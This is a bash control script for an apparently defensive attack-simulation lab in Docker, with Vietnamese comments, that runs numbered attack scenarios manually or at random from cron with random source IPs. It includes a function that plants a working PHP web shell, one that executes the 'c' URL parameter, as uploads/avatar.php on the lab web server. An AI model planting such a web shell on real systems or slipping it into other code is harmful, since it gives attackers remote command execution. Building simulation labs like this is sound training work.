#!/bin/bash
# Điều khiển kịch bản tấn công.
#   ./mo-phong.sh list | run <số> [SRC_IP] | all | auto
#   SRC_IP: IP nguồn của kẻ tấn công trong 10.66.0.128/25 (mặc định 10.66.0.200)
cd "$(dirname "$0")"
host() { case $1 in 05|06|07|09) echo mophong-nhanvien ;; *) echo mophong-attacker ;; esac; }   # không dùng declare -A: bash 3.2 (macOS) không có
add_ip() { docker compose exec -T mophong-attacker ip addr add "$1/24" dev eth0 2>/dev/null || true; }
drop_webshell() {
  docker compose exec -T mophong-web sh -c 'mkdir -p /usr/share/nginx/html/uploads && printf "<?php if(isset(\$_GET[\"c\"])){system(\$_GET[\"c\"]);} ?>\n" > /usr/share/nginx/html/uploads/avatar.php'
}
run() {
  local n src f; n=$(printf %02d "$((10#$1))"); src=${2:-10.66.0.200}; f=$(ls mo-phong/kich-ban/$n-*.sh) || return 1
  echo ">> $(date '+%F %T') $(sed -n 2p $f | sed 's/^# //') [SRC=$src]"
  [ "$(host $n)" = mophong-attacker ] && add_ip "$src"
  [ "$n" = 08 ] && drop_webshell
  docker compose exec -T -e SRC="$src" "$(host $n)" sh /$f "${@:3}"
}
case "${1:-list}" in
  list) for f in mo-phong/kich-ban/0*.sh; do echo "$(basename $f .sh | cut -c1-2)  $(sed -n 2p $f | sed 's/^# //')"; done ;;
  run)  run "${@:2}" ;;
  all)  for n in 01 02 03 04 05 06 07 08 09; do run $n; sleep 20; done ;;
  auto) # chạy từ cron: mỗi lần 40% khả năng có 1 cuộc tấn công ngẫu nhiên, IP nguồn ngẫu nhiên
        [ $((RANDOM % 100)) -lt 40 ] || exit 0
        pool=(01 02 03 03 04 04 05 06 06 07 07 08 09); n=${pool[$((RANDOM % ${#pool[@]}))]}
        src="10.66.0.$((130 + RANDOM % 120))"; [ "$n" = 02 ] && src=10.66.0.200
        sleep $((RANDOM % 600)); run $n $src $([ "$n" = 06 ] && echo 8) ;;
  *) echo "Dùng: $0 list | run <số> [SRC_IP] | all | auto" ;;
esac
